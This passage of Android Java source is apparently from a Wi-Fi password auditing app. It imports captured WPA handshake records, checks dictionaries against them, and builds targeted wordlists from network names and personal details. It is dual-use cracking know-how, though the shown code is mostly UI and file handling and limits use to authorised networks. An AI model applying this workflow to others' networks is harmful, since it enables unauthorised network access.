                        + "\u00b7 信息不完整 —— 格式没错，但关键值缺了/全零（抓包时没抓到有效值）\n"
                        + "\u00b7 格式错误 —— 字段长度或取值根本不合格式（文件本身是坏的，得重新导出）\n"
                        + "\u00b7 不支持 —— 记录类型不在 WPA*01 / WPA*02 之内\n"
                        + "只看字段非空是不够的：MIC 字段没被抹零、帧内 nonce 全零、"
                        + "Key Version 读不出，这些都会让比对结果毫无意义，所以一律拦下，"
                        + "不会伪装成「密码未命中」。\n\n",
                "3) The four material states\n"
                        + "\u00b7 Runnable - fields complete and self-consistent\n"
                        + "\u00b7 Incomplete - format is fine but a key value is missing/zero\n"
                        + "\u00b7 Malformed - field length or value breaks the format (bad export)\n"
                        + "\u00b7 Unsupported - record type is not WPA*01 / WPA*02\n"
                        + "Non-empty fields are not enough: an un-scrubbed MIC field, an all-zero "
                        + "nonce or an unreadable Key Version makes the comparison meaningless, so "
                        + "those are blocked instead of disguised as a miss.\n\n"));

        b.append(L.s("④ 结果有五种，别混\n"
                        + "\u00b7 命中 —— 字典里就有这个密码（口令默认打码，可显示/复制）\n"
                        + "\u00b7 未命中 —— 字典确实跑满了，里面没有\n"
                        + "\u00b7 已取消 —— 跑了一半被你停掉，什么结论都下不了（不算未命中）\n"
                        + "\u00b7 材料异常 —— 根本没开跑\n"
                        + "\u00b7 执行失败 —— 引擎报错\n\n",
                "4) Five outcomes, do not mix them up\n"
                        + "\u00b7 Hit - the dictionary contains the password\n"
                        + "\u00b7 Miss - the dictionary was fully exhausted, no match\n"
                        + "\u00b7 Cancelled - you stopped it; nothing can be concluded\n"
                        + "\u00b7 Bad material - it never ran\n"
                        + "\u00b7 Failed - the engine errored\n\n"));

        b.append(L.s("⑤ 字典指纹 / 「与当前选择一致」\n"
                        + "指纹是这本字典内容的 SHA-256 前 12 位。条数和名字都可能重名，"
                        + "指纹不会 —— 所以开跑时会把当时那本冻结下来，结果卡上记的就是它。\n"
                        + "结果卡第一条就是「这条结果是不是当前材料 + 当前字典」：\n"
                        + "材料按照文件名/类型/SSID/AP MAC 四个字段比，字典按内容指纹比。\n"
                        + "对不上就会写清楚「结果来自谁、你现在选的是谁」，并给你一个"
                        + "「用当前选择再跑一次」。\n\n",
                "5) Dictionary fingerprint / \"matches current selection\"\n"
                        + "The fingerprint is the first 12 hex of the SHA-256 over the "
                        + "dictionary CONTENT. Names and counts can collide; it cannot. The "
                        + "dictionary is frozen when a run starts, and the result card records it.\n"
                        + "The first line of the result card says whether the result belongs to "
                        + "your current material and dictionary.\n\n"));

        b.append(L.s("⑥ 未命中不代表密码绝对安全\n"
                        + "只代表本次材料 + 这本字典的候选集合没找到匹配。\n"
                        + "密码完全可能存在于别的字典、别的候选集合里。\n\n",
                "6) \"No hit\" does not mean safe\n"
                        + "It only means this material and this candidate set found no match.\n"
                        + "The password may well exist in another dictionary.\n\n"));

        b.append(L.s("⑦ 边界\n"
                        + "只用于你自己拥有或已获授权的网络。对别人的网就是违法。",
                "7) Scope\nFor networks you own or are explicitly authorised to test only."));

        io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("审计页怎么用？", "How does this tab work?"), b.toString());
        d.addItem(L.s("去导入材料", "Import material"), dd -> showOfflinePicker());
        d.addItem(L.s("去选字典", "Pick a dictionary"), dd -> showDictPicker());
        d.setPositive(L.s("知道了", "Got it"), null);
        d.show();
    }

    /**
     * 打开字典管理页。
     *
     * <p>唯一入口，命名必须与用户看到的提示语一致（就是「字典管理」）——
     * 上一版这行叫「字典工具（管理 / 生成）」，而空状态提示写的是
     * 「请先去字典管理里新建或导入」，两边用词对不上，等于没有入口。
     */
    private void openDictManager() {
        startActivity(new android.content.Intent(this, DictActivity.class));
    }

    /** 长指纹的紧凑显示（前 12 位，大写）。 */
    private static String shortId(String hex) {
        if (hex == null || hex.isEmpty()) return "\u2014";
        return hex.substring(0, Math.min(12, hex.length()))
                .toUpperCase(java.util.Locale.ROOT);
    }

    /** 兼容旧入口。 */
    private void renderOfflineLog() {
        renderChannelRecords();
    }

    private void renderStrengthLog() {
        renderRecords(runLog.strength, strengthRecBox, strengthLogScroll,
                L.s("尚无记录。输入一个口令点「评估」。",
                        "No records yet. Type a passphrase and hit Check."));
    }

    /**
     * 渲染一个频道的记录列表。
     *
     * <p>从「大块文本日志」换成「一条记录一行」：时间 · 状态 · 对象 · 简短结果。
     * 点一行看完整日志。
     */
    private void renderRecords(io.github.wlmosv_png.wpaforge.audit.RunLog.Channel ch,
                               LinearLayout box, ScrollView scroller, String emptyText) {
        if (box == null) return;
        boolean tail = isNearBottom(scroller) || box.getChildCount() == 0;
        box.removeAllViews();
        java.util.List<io.github.wlmosv_png.wpaforge.audit.RunLog.Line> lines = ch.snapshot();
        if (lines.isEmpty()) {
            if (emptyText != null) box.addView(dimLine(emptyText));
            return;
        }
        for (io.github.wlmosv_png.wpaforge.audit.RunLog.Line ln : lines) {
            final io.github.wlmosv_png.wpaforge.audit.RunLog.Line line = ln;
            TextView row = new TextView(this);
            StringBuilder sb = new StringBuilder();
            sb.append(ln.clock()).append("  ").append(ln.status()).append("  ");
            if (!ln.subject.isEmpty()) sb.append(ln.subject).append("  ");
            sb.append(ln.text);
            row.setText(sb.toString());
            row.setTextSize(AmberTheme.FS_SMALL);
            row.setTextColor(logColor(ln.kind));
            row.setTypeface(Typeface.MONOSPACE);
            row.setLineSpacing(px(3), 1f);
            row.setPadding(px(2), px(3), px(2), px(3));
            if (ln.hasDetail()) row.setOnClickListener(v -> showRecordDetail(line));
            box.addView(row);
        }
        if (tail && scroller != null) {
            final ScrollView s = scroller;
            s.post(() -> s.fullScroll(View.FOCUS_DOWN));
        }
    }

    private boolean isNearBottom(ScrollView sc) {
        if (sc == null || sc.getChildCount() == 0) return true;
        View child = sc.getChildAt(0);
        int diff = child.getBottom() - (sc.getScrollY() + sc.getHeight());
        return diff <= px(24);
    }

    private void showRecordDetail(io.github.wlmosv_png.wpaforge.audit.RunLog.Line ln) {
        io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this,
                ln.clock() + " \u00b7 " + ln.status()
                        + (ln.subject.isEmpty() ? "" : " \u00b7 " + ln.subject),
                ln.detail);
    }

    /** 离线校验频道写一条带上下文的记录。 */
    private void auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind kind, String text) {
        auditLine(kind, "", text, null);
    }

    private void auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind kind,
                           String subject, String text, String detail) {
        runLog.offline.add(System.currentTimeMillis(), kind, subject, text, detail);
        renderChannelRecords();
    }

    /** 字典操作频道写一条记录（与离线校验彻底分开）。 */
    private void dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind kind,
                          String subject, String text, String detail) {
        runLog.dict.add(System.currentTimeMillis(), kind, subject, text, detail);
        if (logChannel == io.github.wlmosv_png.wpaforge.audit.RunLog.Op.DICT) {
            renderChannelRecords();
        } else {
            renderChannelChips();
        }
    }

    /** 口令强度评估频道写一条记录。 */
    private void strengthLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind kind, String text) {
        strengthLine(kind, "", text, null);
    }

    private void strengthLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind kind,
                              String subject, String text, String detail) {
        runLog.strength.add(System.currentTimeMillis(), kind, subject, text, detail);
        renderStrengthLog();
    }

    /** 级别 -> 颜色。 */
    private int logColor(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind k) {
        switch (k) {
            case OK:       return AmberTheme.OK;
            case WARN:     return AmberTheme.WARN;
            case FAIL:     return AmberTheme.DANGER;
            case CANCEL:   return AmberTheme.ACCENT_SOFT;
            case PROGRESS: return AmberTheme.TEXT_DIM;
            default:       return AmberTheme.TERM_FG;
        }
    }

    /**
     * 为某个 SSID 准备派生线索。
     *
     * <h3>为什么必须有这个函数（真实缺陷）</h3>
     * {@link io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder#build} 里，
     * SSID 派生是否生效只由 {@code seeds != null && seeds.useSsid} 决定。
     * 旧实现调用的是两参重载（{@code seeds == null}），于是「按材料 SSID 派生字典」
     * 实际产出的是一份**与 SSID 完全无关**的通用弱口令表（实测 40 条，
     * 由 build 自己给出的说明写着「SSID 派生: 关」），
     * 而字典名却是 {@code 定向派生 · <SSID>} ——
     * 名字说 A、内容其实是 B，用户事后核对时无从发现。
     *
     * <p>这里显式给一个 {@code useSsid = true} 的线索模型：用户点的就是
     * 「按 SSID 派生」，这一项必须是开。
     *
     * <p>线索只从**同一个网络**取：材料 SSID 与破解页选中的目标一致时才复用它的画像，
     * 否则一条线索都不用（别人的手机号不应该是这个网的密码素材）。
     * 复用走 encode/decode 克隆，避免把用户保存的画像在内存里改掉。
     */
    private io.github.wlmosv_png.wpaforge.audit.SeedModel seedModelForSsid(String ssid) {
        io.github.wlmosv_png.wpaforge.audit.SeedModel m;
        String cur = targetNet == null || targetNet.ssid == null
                ? "" : targetNet.ssid.trim();
        if (!cur.isEmpty() && cur.equalsIgnoreCase(ssid.trim())) {
            io.github.wlmosv_png.wpaforge.audit.SeedModel src =
                    profileForCurrentTarget().seeds;
            m = io.github.wlmosv_png.wpaforge.audit.SeedModel.decode(
                    src == null ? "" : src.encode());
        } else {
            m = new io.github.wlmosv_png.wpaforge.audit.SeedModel();
        }
        m.useSsid = true;
        return m;
    }

    /**
     * 把「从服务 / 队列权威重建」的当前字典同步进工作台与持久层。
     *
     * <p>审计页只认工作台里的快照。如果只在别处给 {@code currentDict} 赋值，
     * 就会出现「破解页显示有字典、审计页说没有」这类前后不一致 ——
     * 所以每一个给 {@code currentDict} 赋值的权威入口都必须带上这一步。
     */
    private void syncWorkbenchDict() {
        if (currentDict == null || currentDict.isEmpty()) {
            workbench.clearDictionary();
            renderAudit();
            return;
        }
        if (workbench.setDictionary(currentDictName, currentDictSource, currentDictPath,
                currentDict)) {
            io.github.wlmosv_png.wpaforge.DictSnapshotStore.save(this, workbench.dictionary());
            dictEpoch++;
        }
        renderAudit();
    }

    /** 字节数的人话。 */
    private static String fmtBytes(long b) {
        if (b <= 0) return "\u2014";
        if (b < 1024) return b + " B";
        if (b < 1024 * 1024) return String.format(java.util.Locale.ROOT, "%.1f KB", b / 1024.0);
        return String.format(java.util.Locale.ROOT, "%.2f MB", b / 1048576.0);
    }

    /**
     * 恢复上次的当前字典。
     *
     * <p>应用重开后 {@code currentDict} 是空的，只显示「未选择」是没用的信息 ——
     * 用户上一秒刚派生过一本。这里按持久化的快照 + **文件指纹**把它读回来；
     * 文件不在了或内容变了就明确说「已失效」，不用来路不明的内容顶替。
     */
    private void restoreDictIfPossible() {
        if (currentDict != null && !currentDict.isEmpty()) return;
        final io.github.wlmosv_png.wpaforge.audit.DictSnapshot saved =
                io.github.wlmosv_png.wpaforge.DictSnapshotStore.load(this);
        if (!saved.present()) return;

        /* 2026-12-05（DictSnapshot 空名误判）：
         *
         * 旧实现只要快照的 filePath 为空就宣布「只存在于内存里，已失效」。
         * 但快照是在 setDictionary 那一刻建的 —— 那次调用若传了空 path
         * （生成器先算候选、稍后才落盘），这条快照就永久是「未落盘」，
         * 此后哪怕文件确实写到了盘上，界面仍说它死了。
         *
         * 真机现象：审计页显示「上次使用的字典「」（336 条，指纹 F089A4C5…）
         * 只存在于内存里」，而 /sdcard/Download/WPAForge-dict/内置生成器.txt
         * 好好的躺在盘上（3405 B / 336 行 / 同一指纹）。
         *
         * 现在改成三级判定：
         *   ① 快照自带 path 且哈希对得上     → 直接用
         *   ② 按内容指纹在两个字典目录里找   → 找到就用（内容即身份）
         *   ③ 都找不到                      → 才说失效，并明确说「找不到同内容文件」
         *
         * 绝不因为「名字是空的」就宣布失效 —— 名字本来就不是身份。
         * 也绝不拿名字匹配到的文件直接当身份：名字只作提示，内容指纹说了算。 */
        String resolvedPath = saved.filePath;
        if (!saved.selfPathUsable()) {
            final java.io.File pub = io.github.wlmosv_png.wpaforge.audit.DictStore.defaultDir(this);
            final java.io.File priv = io.github.wlmosv_png.wpaforge.audit.DictStore.privateDir(this);
            java.io.File found = saved.findOnDiskByContent(pub, priv);
            if (found == null) {
                /* 内容也找不到 —— 这时才真的失效。文案要说清是哪一级没找到，
                 * 不能笼统说「只在内存里」（那句话在文件明明存在时是误导）。 */
                dictRestoreNote = L.f(
                        "上次使用的字典「%s」（%d 条，指纹 %s）在字典目录里找不到同内容文件，"
                                + "应用重开后无法恢复。请重新选择或派生一本。",
                        "The last dictionary \"%s\" (%d entries, id %s) has no matching file "
                                + "in the dictionary folders, so it cannot be restored after a "
                                + "restart. Pick or derive one again.",
                        saved.name.isEmpty() ? L.s("(未命名)", "(unnamed)") : saved.name,
                        saved.count, saved.fingerprint());
                return;
            }
            resolvedPath = found.getAbsolutePath();
        }
        final String path = resolvedPath;
        final long epoch = dictEpoch;   // 恢复开始时的代际
        new Thread(() -> {
            String nowHash = io.github.wlmosv_png.wpaforge.audit.DictSnapshot
                    .sha256OfFile(path);
            java.util.List<Candidate> loaded = null;
            if (!nowHash.isEmpty() && nowHash.equals(saved.fileSha256)) {
                try {
                    loaded = io.github.wlmosv_png.wpaforge.audit.DictStore.load(
                            new java.io.File(path), 0);
                } catch (Throwable ignored) {
                }
            }
            final java.util.List<Candidate> r = loaded;
            final String h = nowHash;
            ui.post(() -> {
                // 代际/占用校验：算指纹是秒级操作，这段时间里用户完全可能自己挑了一本。
                // 没有这道检查，后到的恢复 post 会把用户刚选的字典**覆盖回**"上次那本"，
                // 而且连续两次 Toast，用户还以为是自己点出来的。
                if (dictEpoch != epoch
                        || (currentDict != null && !currentDict.isEmpty())) {
                    return;
                }
                if (r != null && !r.isEmpty() && saved.matches(r)) {
                    /* 恢复时把名字补上：空名会让下次重开继续显示「未命名」。
                     * 用文件名作名字（去扩展名）—— 那是盘上真实存在的东西，
                     * 比空串诚实。 */
                    String restoreName = saved.name;
                    if (restoreName.isEmpty()) {
                        String fn = new java.io.File(path).getName();
                        restoreName = fn.replaceAll("\\.(txt|lst|dic)$", "");
                    }
                    applyDict(r, restoreName, path, saved.source);
                    dictRestoreNote = "";
                    /* 空名兜底：快照的 name 可能为空（历史数据 / 建快照时没传名）。
                     * 直接显示成「」会让用户以为数据坏了；用「(未命名)」如实说明。 */
                    final String dispName = saved.name.isEmpty()
                            ? L.s("(未命名)", "(unnamed)") : saved.name;
                    dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO, dispName,
                            L.s("已恢复上次使用的字典", "Restored the last dictionary"),
                            L.f("名称: %s\n条数: %d\n内容指纹: %s\n文件: %s\n文件指纹: %s",
                                    "Name: %s\nEntries: %d\nContent id: %s\nFile: %s\nFile id: %s",
                                    dispName, r.size(), saved.fingerprint(), path,
                                    saved.fileId()));
                } else {
                    dictRestoreNote = L.f(
                            "上次使用的字典「%s」（%d 条，指纹 %s）已失效：%s。"
                                    + "为避免跑错内容，请重新选择或派生一本。",
                            "The last dictionary \"%s\" (%d entries, id %s) is stale: %s. "
                                    + "Pick or derive one again to avoid running the wrong content.",
                            saved.name.isEmpty() ? L.s("(未命名)", "(unnamed)") : saved.name,
                            saved.count, saved.fingerprint(),
                            h.isEmpty()
                                    ? L.s("文件不存在或不可读", "file missing or unreadable")
                                    : L.s("文件内容已被改动", "file content changed"));
                }
                renderAudit();
            });
        }, "wpaforge-dict-restore").start();
    }

    /** 审计页的「内置生成器」：与破解页同一条实现（先落盘再设为当前字典）。 */
    private void buildGenericDictFromAudit() {
        dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO,
                L.s("内置生成器", "Built-in generator"),
                L.s("正在编排通用载荷…", "Building the built-in dictionary..."), null);
        buildGenericDict(true);
    }


    /** 收集目录下的 22000 材料文件（只认扩展名，不递归）。 */
    private void scanHcFiles(java.io.File dir, java.util.List<java.io.File> out) {
        java.io.File[] fs = dir.listFiles();
        if (fs == null) return;
        for (java.io.File f : fs) {
            if (!f.isFile()) continue;
            String n = f.getName().toLowerCase();
            if (n.endsWith(".hc22000") || n.endsWith(".22000")) out.add(f);
        }
    }

    /**
     * 导入材料的入口：**直接**打开系统文件选择器。
     *
     * <p>1.9.44 起不再让用户先过一层「两条通道」的弹窗 —— 抽查显示大多数人
     * 只是被那道选择挡住。SAF 是唯一不依赖任何存储权限、且任何目录都能取的通道，
     * 就是它了；「扫描 Download」作为备用路径单独留一行。
     *
     * <p>修复前这里直接 {@code new File("/sdcard/Download").listFiles()}：
     * 在分区存储下（targetSdk 35、未申请 MANAGE_EXTERNAL_STORAGE），应用只能看到
     * **本应用自己写入**的 Download 文件，别人放进去的材料一律不可见；而且
     * {@code listFiles()} 返回 null 时静默跳过，最终统一塌成一句
     * 「没找到 .hc22000 / .22000 文件」—— 用户拿不到任何可执行信息。
     */
    private void showOfflinePicker() {
        if (offlineBusy) {
            Toast.makeText(this, L.s("正在比对，等这一轮结束", "Already running"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        pickOfflineFileViaSaf();
    }

    /** 备用通道：扫描 Download（只对「本应用可见的文件」有效，扫不到就说明原因）。 */
    private void showDownloadScan() {
        final java.util.List<java.io.File> files = new java.util.ArrayList<>();
        scanHcFiles(new java.io.File("/sdcard/Download"), files);
        scanHcFiles(new java.io.File("/sdcard/Download/WPAForge-hc"), files);
        java.util.Collections.sort(files, (a, b) -> a.getName().compareToIgnoreCase(b.getName()));

        io.github.wlmosv_png.wpaforge.ui.NetDialog dlg =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(
                        this, L.s("Download 目录里的材料", "Material in Download"), null);
        if (files.isEmpty()) {
            dlg.addHint(L.s(
                    "没有发现材料。\n"
                            + "Android 11 起，应用只能看到自己写入的 Download 文件；"
                            + "由其他应用或电脑放进来的材料请用上面第 ① 步的选择器。\n"
                            + "已扫描 /sdcard/Download 与 /sdcard/Download/WPAForge-hc。",
                    "Nothing found.\n"
                            + "Since Android 11 an app only sees Download files it wrote itself; "
                            + "material placed by other apps or a PC must go through the picker "
                            + "in step 1.\n"
                            + "Scanned /sdcard/Download and /sdcard/Download/WPAForge-hc."));
        } else {
            for (java.io.File f : files) {
                final java.io.File pick = f;
                dlg.addItem(f.getName() + "  (" + Math.max(1, f.length() / 1024) + " KB)",
                        d -> runOfflineRead(pick));
            }
        }
        dlg.setNegative(L.s("取消", "Cancel"), null);
        dlg.show();
    }

    /** 启动系统文件选择器（SAF）—— 不依赖任何存储权限的读取通道。 */
    private void pickOfflineFileViaSaf() {
        try {
            android.content.Intent i = new android.content.Intent(
                    android.content.Intent.ACTION_OPEN_DOCUMENT);
            i.addCategory(android.content.Intent.CATEGORY_OPENABLE);
            i.setType("*/*");
            // 22000 材料是纯文本，但各家文件管理器给的 MIME 并不统一，
            // 这里给一组常见值再加 */* 兜底，避免文件被选择器灰掉。
            i.putExtra(android.content.Intent.EXTRA_MIME_TYPES,
                    new String[]{"application/octet-stream", "text/plain", "*/*"});
            i.addFlags(android.content.Intent.FLAG_GRANT_READ_URI_PERMISSION);
            startActivityForResult(i, REQ_OFFLINE_PICK);
        } catch (Throwable t) {
            appendLog(L.s("无法打开系统文件选择器: ", "Cannot open the system file picker: ")
                    + io.github.wlmosv_png.wpaforge.audit.OfflineImport
                    .classifyReadFailure(t));
        }
    }

    /** 系统文件选择器的返回。取消 / 没数据都算「没有选择文件」，不再静默。 */
    private void handleOfflinePick(int resultCode, android.content.Intent data) {
        final android.net.Uri uri = data == null ? null : data.getData();
        if (resultCode != RESULT_OK || uri == null) {
            auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.CANCEL,
                    L.s("已取消选择材料文件（没有选中任何文件）。",
                            "Material selection cancelled (no file picked)."));
            return;
        }
        // 这里原本申请持久化读取授权，但全链路没有任何地方保存/复用这个 URI，
        // 失败还被 catch(Throwable ignored) 静默吞掉 —— 属于"看着有用、实际不用、
        // 出错还看不见"的死代码（每次导入还会占一个持久授权名额且永不释放）。
        // 本次读取靠的是本次的临时授权，够用，所以直接去掉。
        runOfflineReadUri(uri);
    }

    /** 从 Content URI 读材料 —— 绝不假设 URI 能转成普通文件路径。 */
    private void runOfflineReadUri(final android.net.Uri uri) {
        final String shown = uriDisplayName(uri);
        appendLog(L.s("读取材料: ", "Reading: ") + shown);
        new Thread(() -> {
            final io.github.wlmosv_png.wpaforge.audit.OfflineImport.Result r;
            try {
                r = readOfflineText(getContentResolver().openInputStream(uri));
            } catch (Throwable t) {
                ui.post(() -> reportOffline(shown, io.github.wlmosv_png.wpaforge.audit
                        .OfflineImport.classifyReadFailure(t), null, t));
                return;
            }
            ui.post(() -> reportOffline(shown, r.status, r, null));
        }, "wpaforge-offline-read").start();
    }

    /** 取 URI 的显示名；失败时退回 URI 末段，绝不抛。 */
    private String uriDisplayName(android.net.Uri uri) {
        try {
            android.database.Cursor c = getContentResolver().query(uri,
                    new String[]{android.provider.OpenableColumns.DISPLAY_NAME},
                    null, null, null);
            if (c != null) {
                try {
                    if (c.moveToFirst()) {
                        String n = c.getString(0);
                        if (n != null && !n.isEmpty()) return n;
                    }
                } finally {
                    c.close();
                }
            }
        } catch (Throwable ignored) {
        }
        String last = uri.getLastPathSegment();
        return last == null ? String.valueOf(uri) : last;
    }

    /**
     * 读文本：上限 4 MB，超出即判 TOO_LARGE。
     *
     * <p>判定逻辑放在 {@code OfflineImport.analyzeStream}，这里只负责打开与关闭流 ——
     * 让门禁测试能直接跑同一条代码路径，而不是各自一套。
     */
    private io.github.wlmosv_png.wpaforge.audit.OfflineImport.Result readOfflineText(
            java.io.InputStream raw) throws Exception {
        try {
            return io.github.wlmosv_png.wpaforge.audit.OfflineImport.analyzeStream(raw);
        } finally {
            if (raw != null) try {
                raw.close();
            } catch (Throwable ignored) {
            }
        }
    }

    /**
     * 统一出口：把「读取 / 解析」两段的结论翻成人话，并说清下一步。
     *
     * <p>修复前这里只有两种输出：「没找到文件」和「文件里没有可用材料」。
     * 现在按 {@link io.github.wlmosv_png.wpaforge.audit.OfflineImport.Status}
     * 分别给出原因与处置动作。
     */
    /**
     * 统一收口：读取 / 解析失败除了写日志，还要落到结果卡上。
     *
     * <p>否则「材料有问题」只活在一行日志里，一翻页就没了；用户下次看到结果卡
     * 还是上一次的命中，会以为材料一直是好的。
     */
    private void reportOffline(String name,
                               io.github.wlmosv_png.wpaforge.audit.OfflineImport.Status st,
                               io.github.wlmosv_png.wpaforge.audit.OfflineImport.Result r,
                               Throwable err) {
        reportOfflineInner(name, st, r, err);
        if (st == io.github.wlmosv_png.wpaforge.audit.OfflineImport.Status.OK) return;
        String why;
        switch (st) {
            case EMPTY:         why = L.s("文件为空", "file is empty"); break;
            case FORMAT_INVALID: why = L.s("不是合法的 22000 记录", "not a valid 22000 line"); break;
            case UNSUPPORTED:   why = L.s("记录类型不支持", "unsupported record type"); break;
            case TOO_LARGE:     why = L.s("文件超过 4 MB", "file exceeds 4 MB"); break;
            case INCOMPLETE:    why = L.s("记录合法但缺 SSID（隐藏网络），无法用于离线校验",
                                    "well-formed records but no SSID (hidden network) - cannot "
                                            + "be used for an offline check"); break;
            case NO_FILE:       why = L.s("没有拿到文件", "no file was returned"); break;
            case NO_ACCESS:     why = L.s("没有读取授权", "read access was not granted"); break;
            default:            why = err == null ? L.s("读取失败", "read failed") : String.valueOf(err);
        }
        if (st == io.github.wlmosv_png.wpaforge.audit.OfflineImport.Status.TOO_LARGE
                && r != null && r.bytes > 0) {
            why = why + L.s("（实际 " + fmtBytes(r.bytes) + "）",
                    " (actual " + fmtBytes(r.bytes) + ")");
        }
        // 步骤 ①/② 的状态必须跟着走：材料没进来，后面三步不该还停在旧状态。
        offEntries = null;
        diagOpen.clear();
        workbench.onMaterialProblem(name, why);
        lastEntry = null;
        lastReport = null;
        setVerdict(verdictOf(
                io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.BAD_MATERIAL,
                null, name, workbench.dictionary(), 0, 0, "", why));
        renderAudit();
    }

    private void reportOfflineInner(String name,
                                    io.github.wlmosv_png.wpaforge.audit.OfflineImport.Status st,
                                    io.github.wlmosv_png.wpaforge.audit.OfflineImport.Result r,
                                    Throwable err) {
        switch (st) {
            case OK:
                break;
            case EMPTY:
                auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL,
                        L.s("材料解析失败: 文件是空的（或只有空行 / 注释行）。",
                        "Parse failed: the file is empty (or only blank/comment lines)."));
                appendLog(L.s("下一步: 确认材料文件已写完整，重新导出一份再试。",
                        "Next: re-export the capture - it looks truncated to zero content."));
                return;
            case FORMAT_INVALID:
                appendLog(L.f("材料解析失败: 没有一行是合法的 hashcat 22000 记录（不合格行 %d）。",
                        "Parse failed: no valid hashcat 22000 line (bad lines: %d).",
                        r == null ? 0 : r.bad));
                appendLog(L.s(
                        "下一步: 每行应形如 WPA*01*... 或 WPA*02*...；"
                                + "确认不是把 .pcap/.cap 直接改了扩展名，"
                                + "导出请用 hcxpcapngtool 或 hcxdumptool。",
                        "Next: each line must look like WPA*01*... or WPA*02*...; make sure the file "
                                + "is not a .pcap/.cap renamed; export with hcxpcapngtool or hcxdumptool."));
                return;
            case UNSUPPORTED:
                appendLog(L.f("材料解析失败: 记录类型不支持（%d 条）。",
                        "Parse failed: unsupported record type (%d entries).",
                        r == null ? 0 : r.unsupported));
                appendLog(L.s("下一步: 本功能只处理 PMKID（WPA*01）与 EAPOL（WPA*02）两种记录。",
                        "Next: only PMKID (WPA*01) and EAPOL (WPA*02) records are supported."));
                return;
            case INCOMPLETE:
                // 这不是"文件坏了"，是"材料用不了" —— 处置完全不同。
                // 原来它被算成「不是合法的 22000 记录」，把用户引向"重新导出"这条走不通的路。
                auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN, name,
                        L.f("记录格式合法，但 %d 条都缺少 SSID。",
                                "%d well-formed record(s), but all lack an SSID.",
                                r == null ? 0 : r.noSsid),
                        L.s("SSID 是派生 PMK 必需的：没有它，任何候选都无法比对，"
                                + "所以这一份材料无法用于离线校验。\n"
                                + "下一步：换一份抓到了 SSID 的材料（抓包时等目标广播 beacon，"
                                + "或换一条已关联上的记录）—— 不需要重新导出同一个文件。",
                                "The SSID is required to derive the PMK: without it no candidate "
                                        + "can ever match, so this material cannot be used for an "
                                        + "offline check.\nNext: use a capture that contains the "
                                        + "SSID (wait for the target's beacon, or pick a record from "
                                        + "an associated session) - re-exporting the same file will "
                                        + "not help."));
                appendLog(L.s("材料不可用: 缺 SSID（隐藏网络）。不是文件损坏，换个材料即可。",
                        "Material unusable: SSID missing (hidden network). The file is not "
                                + "corrupt - use a different capture."));
                return;
            case TOO_LARGE:
                appendLog(L.s("材料读取失败: 文件超过 4 MB。", "Read failed: file exceeds 4 MB."));
                appendLog(L.s("下一步: 离线校验只针对单次抓包材料，先裁剪到 4 MB 以内。",
                        "Next: offline check targets one capture; trim the file below 4 MB first."));
                return;
            case NO_FILE:
                appendLog(L.s("材料读取失败: 没有拿到文件。", "Read failed: no file was returned."));
                appendLog(L.s("下一步: 重新点「选择材料文件」，在系统文件选择器里选中一个文件。",
                        "Next: tap the button again and pick a file in the system picker."));
                return;
            case NO_ACCESS:
                appendLog(L.s("材料读取失败: 系统没有授予该文件的读取权限。",
                        "Read failed: the system did not grant read access to that file."));
                appendLog(L.s("下一步: 重新选择一次；若仍失败，换 Download 目录下的文件，"
                                + "或在系统文件选择器里对该目录授权。",
                        "Next: select it again; if it still fails, use a file under Download, "
                                + "or grant access to that folder from the system picker."));
                return;
            default:
                appendLog(L.s("材料读取失败: ", "Read failed: ")
                        + (err == null ? L.s("未知错误", "unknown error") : String.valueOf(err)));
                appendLog(L.s("下一步: 确认文件没有被其他应用占用，或换一个文件再试。",
                        "Next: make sure no other app is holding the file, or try another file."));
                return;
        }

        // 解析成功：材料进步骤 ①/②，由用户在步骤 ② 里选一条，再在步骤 ④ 开跑。
        // （旧版在这里弹一个「选哪条」的对话框，把顺序打乱了：用户还没看到材料诊断
        //   就被要求做选择，选完才第一次见到字段。）
        java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> entries = r.entries;
        offEntries = entries;
        diagOpen.clear();
        workbench.onMaterialOk(name, r.bytes, r.sha256,
                r.count(), r.pmkid, r.eapol);
        auditLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK, name,
                L.f("材料就绪: %d 条（PMKID %d / EAPOL %d）",
                        "Material ready: %d entries (%d PMKID / %d EAPOL)",
                        r.count(), r.pmkid, r.eapol),
                L.f("文件: %s\n大小: %s\nSHA-256: %s\n记录数: %d\nPMKID: %d\nEAPOL: %d",
                        "File: %s\nSize: %s\nSHA-256: %s\nRecords: %d\nPMKID: %d\nEAPOL: %d",
                        name, fmtBytes(r.bytes),
                        r.sha256.isEmpty() ? "\u2014" : r.sha256,
                        r.count(), r.pmkid, r.eapol)
                        + (r.comments > 0
                                ? L.f("\n跳过注释行: %d", "\ncomment lines skipped: %d", r.comments)
                                : "")
                        // 缺 SSID 的记录原来**静默消失**：只报 count()，不说少了多少。
                        + (r.noSsid > 0
                                ? L.f("\n跳过（缺 SSID，隐藏网络）: %d",
                                      "\nskipped (no SSID, hidden network): %d", r.noSsid)
                                : ""));

        // 自动选中第一条**可执行**的材料，这样单条材料可以一步开跑；
        // 多条材料时用户可以在步骤 ② 里改选。
        // 必须扫**全部**条目：只扫前 MAX_DIAG_CARDS 条时，一份上千条记录的文件里
        // 唯一可执行的那条若排在后面，会自动选中第 1 条（恰好不可执行），
        // 用户看到"就绪"却永远跑不了。
        int pick = -1;
        int scan = entries.size();
        for (int i = 0; i < scan; i++) {
            if (io.github.wlmosv_png.wpaforge.audit.MaterialDoctor
